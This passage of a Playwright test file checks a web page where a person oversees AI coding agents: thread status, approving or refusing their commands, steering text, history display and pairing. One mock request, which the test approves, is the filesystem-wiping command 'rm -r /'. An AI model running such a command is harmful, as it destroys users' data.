    await expect(page.getByRole('heading',{name:'Change, 4 lines'})).toBeVisible(); await expect(page.getByRole('heading',{name:'New file, 2 lines'})).toBeVisible(); assert.equal(await pre(0).evaluate(({textContent})=>textContent),' a\n-b\n+c\n+d\u27e8U+202E\u27e9\n');
    assert.deepEqual(await pre(0).locator('span').evaluateAll(found=>found.map(({dataset})=>dataset.sign)),['','-','+']); await expect(pre(1).locator('[data-sign]')).toHaveCount(0); await expect(page.getByText('Careful: this has characters')).toBeVisible(); await close();
  },
  async 'what is quiet stands out, and what the owner has seen steps back'() {
    const past = minutes => new Date(Date.now()-minutes*60000).toISOString(), quiet = thread({title:'Quiet',state:'WORKING',changed_at:past(14)}), busy = thread({title:'Busy',state:'WORKING',changed_at:past(3)}), done = thread({title:'Tax',events:2,changed_at:past(9)});
    const s = {threads:[quiet,busy,done],entries:{[done.id]:[told(1,'Go','DONE'),said(2,'All tests pass.')],[quiet.id]:[said(1,'I look.')]},said:{[done.id]:'All tests pass.',[quiet.id]:'I look.'}}, {page,close,row,home,show} = await open(s);
    await expect(row('Quiet')).toContainText('Codex is working, but nothing new for 14 min'); await expect(row('Quiet')).toHaveAttribute('data-quiet','true'); await expect(row('Busy')).toHaveAttribute('data-quiet','false'); await expect(row('Busy').locator('small')).toHaveText('Codex is working'); await expect(row('Tax').locator('q')).toHaveText('All tests pass.'); await expect(row('Tax')).toHaveAttribute('data-news','true');
    await show('Tax'); await expect(page.locator('[data-seq="2"]')).toBeVisible(); await expect(row('Busy').locator('small')).toHaveText('Codex'); await expect(row('Quiet').locator('small')).toContainText('nothing new for 14 min'); await home(); await expect(row('Tax').locator('q')).toHaveCount(0); await expect(row('Tax')).toContainText('Codex has finished, 9 min ago');
    await show('Quiet'); await expect(page.locator('[data-seq="1"]')).toBeVisible(); await home(); await expect(row('Quiet').locator('q')).toHaveText('I look.'); done.events = 3; await expect(row('Tax').locator('q')).toHaveText('All tests pass.'); await close();
  },
  async 'after an answer the next question is one key away'() {
    const [one,first] = waitsFor('One',{},{command:'ls'}), [two,second] = waitsFor('Two',{},{command:'rm -r /'}), s = {threads:[one,two],waiting:[first,second]}, {page,close,show,allow,title} = await open(s); await show('One'); await ready(allow);
    await page.keyboard.press('Control+Enter'); const next = page.getByRole('button',{name:'Next: Two'}); await expect(next).toBeFocused(); await page.keyboard.press('Enter'); await expect(page.locator('.part pre')).toHaveText('rm -r /'); await expect(title).toBeFocused();
    await page.keyboard.press('Control+Enter'); await sleep(200); assert.equal(s.decisions.length,1); await ready(allow); await page.keyboard.press('Control+Enter'); await expect(page.getByText('Allowed. Nothing else needs you.')).toBeVisible(); assert.deepEqual(s.decisions.map(([id])=>id),[first.id,second.id]);
    await show('One'); await expect(page.locator('.banner')).toHaveCount(0); await show('Two'); await expect(page.locator('.banner')).toHaveCount(0); await close();
  },
  async 'a no can say what should happen instead'() {
    const [one,first] = waitsFor('One'), [two,second] = waitsFor('Two',{agent:'cursor',can_add:false}), s = {threads:[one,two],waiting:[first,second]}, {page,close,show,instead} = await open(s); let fail = true;
    s.hook = async({path,route})=>{if(fail && path.endsWith('/decision')) {fail = false; await route.abort(); return true;}};
    await show('One'); await instead.fill('Use the test copy'); await sleep(1100); await instead.press('Enter'); await expect(page.getByRole('alert')).toContainText('nobody knows whether this arrived'); await expect(instead).toHaveValue('Use the test copy'); assert.equal(s.orders.length,0);
    await page.getByRole('button',{name:"Don't allow, and send"}).click(); await expect.poll(()=>s.orders.map(({kind,text})=>[kind,text])).toEqual([['STEER','Use the test copy']]); assert.deepEqual(s.decisions.map(([,allow])=>allow),[false,false]);
    await expect(page.getByText('Not allowed. The AI is told.')).toBeVisible(); await expect(page.locator('.talk textarea')).toHaveValue(''); await expect(page.locator('.yours')).toHaveCount(1);
    await show('Two'); await expect(page.getByText('you can write to it when it has finished')).toBeVisible(); await expect(instead).toHaveCount(0); await close();
  },
  async 'words for one question do not refuse the next one'() {
    const [one,first] = waitsFor('One'), second = wish(one,{command:'make b'}), s = {threads:[one],waiting:[first,second]}, {page,close,show,instead} = await open(s); await show('One'); await instead.fill('Not this'); await sleep(1100);
    await page.keyboard.press('Enter'); await expect.poll(()=>s.decisions.length).toBe(1); await expect(page.locator('.part pre')).toHaveText('make b'); await instead.fill('x'); await page.keyboard.press('Enter'); await sleep(200); assert.equal(s.decisions.length,1); await expect(instead).toHaveValue('x'); await close();
  },
  async 'whoever comes back sees where the new part begins'() {
    const one = thread({state:'WORKING'}), list = Array.from({length:30},(_,i)=>said(i+1,'m'+(i+1))), s = {threads:[one,thread({title:'Two'})],entries:{[one.id]:list}}, {page,close,show,home} = await open(s), mark = page.getByText('New since you last looked');
    await show('One'); await expect(page.locator('[data-seq="30"]')).toBeInViewport(); await expect(mark).toHaveCount(0); list.push(did(31,'COMMAND',{text:'a',exit_code:0})); await expect(page.getByText('Codex ran 1 command')).toBeVisible(); await expect(mark).toHaveCount(0); await home();
    list.push(did(32,'COMMAND',{text:'b',exit_code:0})); for(let i=33;i<=70;i++) list.push(said(i,'m'+i)); await show('One'); await expect(mark).toBeInViewport(); await expect(page.locator('[data-seq="70"]')).not.toBeInViewport(); await expect(page.getByText('Codex ran 1 command')).toHaveCount(2);
    await home(); await show('One'); await expect(page.locator('[data-seq="70"]')).toBeInViewport(); await expect(mark).toHaveCount(0); await close();
  },
  async 'when every place is taken, the page offers to close what is finished'() {
    const done = thread({title:'Finished work',changed_at:new Date(Date.now()-9e6).toISOString()}), newer = thread({title:'Newer'}), s = {threads:[newer,done,...Array.from({length:4},(_,i)=>thread({title:'W'+i,state:'WORKING'}))]}, {page,close,fresh} = await open(s), go = page.getByRole('button',{name:'Start',exact:true});
    await fresh.fill('One more'); await expect(go).toBeDisabled(); await fresh.press('Enter'); await sleep(200); assert.equal(s.begun.length,0); await page.getByRole('button',{name:'Close “Finished work” to make room'}).click();
    await expect(go).toBeEnabled(); assert.deepEqual(s.orders.map(({thread,kind})=>[thread,kind]),[[done.id,'CLOSE']]); await fresh.press('Enter'); await expect.poll(()=>s.begun.length).toBe(1); await close();
  },
  // ---- What the page says ----
  async 'the page says what is not known'() {
    let down = false; const lost = thread({title:'Lost',state:'UNKNOWN',waiting_requests:1}), old = thread({title:'Old',state:'CLOSED',can_start:true,folder:null}), s = {threads:[lost,old],running:1,may_run:2,more_waiting:true,waiting:[wish(lost)],hook:async({route,path})=>{if(down && path.startsWith('/v1/')) {await route.abort(); return true;}}};
    s.entries = {[lost.id]:[told(1,'First','UNKNOWN'),told(2,'Second','REFUSED','stopped'),told(3,'Third','DONE')]}; const {page,close,show,row,field,home} = await open(s);
    await expect(row('Lost')).toContainText('Codex wants to run a command'); await expect(page.getByText('Only the oldest 1 questions are shown.')).toBeVisible(); s.waiting = []; s.more_waiting = false; lost.waiting_requests = 0; await expect(row('Lost')).toContainText('Contact with Codex was lost');
    await show('Lost'); await expect(page.getByText('nobody knows what it finished. Its last program may still run.')).toBeVisible();
    await expect(page.locator('[data-seq="1"]')).toContainText('Nobody knows whether this arrived.'); await expect(page.locator('[data-seq="2"]')).toContainText('Not delivered: your stop came first.'); await expect(page.locator('[data-seq="3"] small')).toHaveCount(0);
    await show('Old'); await expect(page.getByText('so it cannot go on')).toBeVisible(); await expect(field).toBeDisabled();
    await home(); await page.getByRole('button',{name:'Settings'}).click(); await expect(page.getByText('1 open now, and 6 are possible at once. 2 more ended, but it is not confirmed')).toBeVisible();
    down = true; await expect(page.getByText('Panestria does not answer. What you see may be old. Trying again…')).toBeVisible(); await close();
  },
  async 'the history has no silent gap and no old state'() {
    const one = thread({state:'WORKING'}), asked = wish(one), list = Array.from({length:120},(_,i)=>said(i+1,'m'+(i+1))), [closed,release] = gate(); list[75] = did(76,'REQUEST'); Object.assign(list[75],{request_id:asked.id,request_state:'REFUSED'});
    const s = {threads:[one],known:[asked],entries:{[one.id]:list},hook:async({url})=>{if(url.searchParams.get('before')==='71') await closed;}}, {page,close,show} = await open(s), entry = seq => page.locator(`[data-seq="${seq}"]`), older = page.getByRole('button',{name:'Show what was before'}); await show('One');
    await expect(entry(76)).toContainText('You did not allow it.'); await entry(76).getByRole('button',{name:'Show it'}).click(); await expect(entry(76).locator('pre')).toHaveText('make test');
    list[80] = told(81,'late','TAKEN'); await expect(entry(81)).toContainText('Being delivered'); list[80] = told(81,'late','DONE'); for(let i=121;i<=140;i++) list.push(said(i,'m'+i)); await expect(entry(140)).toBeVisible(); await expect(entry(81)).not.toContainText('Being delivered');
    await older.click(); for(let i=141;i<=260;i++) list.push(said(i,'m'+i)); await expect(entry(260)).toBeVisible(); release(); await expect(older).toBeEnabled();
    const shown = () => page.locator('[data-seq]').evaluateAll(found=>found.map(element=>Number(element.dataset.seq))), from = first => Array.from({length:261-first},(_,i)=>first+i);
    assert.deepEqual(await shown(),from(211)); await older.click(); await expect(entry(161)).toBeAttached(); assert.deepEqual(await shown(),from(161)); await close();
  },
  async 'the newest is in view, unless the owner reads what is older'() {
    const one = thread({state:'WORKING'}), list = Array.from({length:60},(_,i)=>said(i+1,'m'+(i+1))), s = {threads:[one],entries:{[one.id]:list}}, {page,close,show} = await open(s), entry = seq => page.locator(`[data-seq="${seq}"]`); await show('One');
    await expect(entry(60)).toBeInViewport(); list.push(said(61,'m61')); await expect(entry(61)).toBeInViewport(); await page.locator('.page').hover(); await page.mouse.wheel(0,-900); await sleep(150);
    const at = () => entry(50).evaluate(element=>Math.round(element.getBoundingClientRect().top)), before = await at(); list.push(said(62,'m62')); await expect(entry(62)).toBeAttached(); assert.equal(await at(),before);
    await page.locator('.page').evaluate(element=>{element.scrollTop = 0;}); await sleep(100); const first = await entry(13).evaluate(element=>Math.round(element.getBoundingClientRect().top)); await page.getByRole('button',{name:'Show what was before'}).click(); await expect(entry(1)).toBeAttached();
    assert.ok(Math.abs(await entry(13).evaluate(element=>Math.round(element.getBoundingClientRect().top))-first)<60); await close();
  },
  async 'commands and files are folded, and say what failed'() {
    const one = thread(), s = {threads:[one],entries:{[one.id]:[told(1,'Go','DONE'),did(2,'COMMAND',{text:'make',exit_code:0}),did(3,'COMMAND',{text:'make test',exit_code:2}),did(4,'FILES',{text:'declined',files:['a.py']}),said(5,'Done.'),did(6,'TURN_ENDED',{result:'LIMIT_REACHED'})]}}, {page,close,show} = await open(s); await show('One');
    await expect(page.getByText('make test')).toBeHidden(); await page.getByText('Codex ran 2 commands (1 failed) and did not get to change 1 file').click(); await expect(page.getByText('It failed with the error number 2.')).toBeVisible(); await expect(page.getByText('Not changed, because it was not allowed')).toBeVisible(); await expect(page.getByText('The limit of your plan is reached.')).toBeVisible(); await close();
  },
  // ---- 11: everything else is as before ----
  async 'other parts keep their page'() {
    for(const [scopes,hash] of [['activity ask',''],['agents activity ask','#more']]) {
      const s = {session:false,hash}, {page,close} = await open(s,{pair:false,scopes}); await expect(page.locator('html.home')).toHaveCount(0); await expect(page.getByRole('region',{name:'Ask session',exact:true})).toBeVisible(); await expect(page.getByRole('region',{name:'Agents session',exact:true})).toHaveCount(0);
      assert.equal(await page.evaluate(()=>getComputedStyle(document.body).overflow),'visible'); await close();
    }
    const s = {scopes:['agents']}, {page,close} = await open(s,{pair:false}); await expect(page.getByRole('heading',{name:'Load this page again'})).toBeVisible(); await close();
  },
  async 'without an AI the page says so'() {
    const s = {agents:[{agent:'codex',reason:'agent_unavailable'}]}, {page,close,fresh} = await open(s); await expect(page.getByRole('heading',{name:'No AI is ready yet'})).toBeVisible(); await expect(page.getByText('Not set up on this computer')).toBeVisible(); await expect(fresh).toHaveCount(0); await close();
  },
  async 'a wrong code says so, and a right one opens the page by itself'() {
    const s = {session:false}, {page,close,enter,fresh} = await open(s,{pair:false}); await expect(page.getByText('panestria pair-code --scope agents')).toBeVisible(); await enter('00000000'); await expect(page.getByRole('alert')).toContainText('That code did not work.'); await enter('abcd-ef12'); await expect(fresh).toBeFocused(); await close();
  },
};
const chosen = Object.entries(tests).filter(([name])=>name.includes(process.argv[2] ?? '')), failures = [];
for(const [name,test] of chosen) try {await test();} catch(error) {failures.push(`${name}: ${error.stack}`);}
await browser.close(); console.log(JSON.stringify({passed:chosen.length-failures.length,failures})); process.exit(failures.length ? 1 : 0);
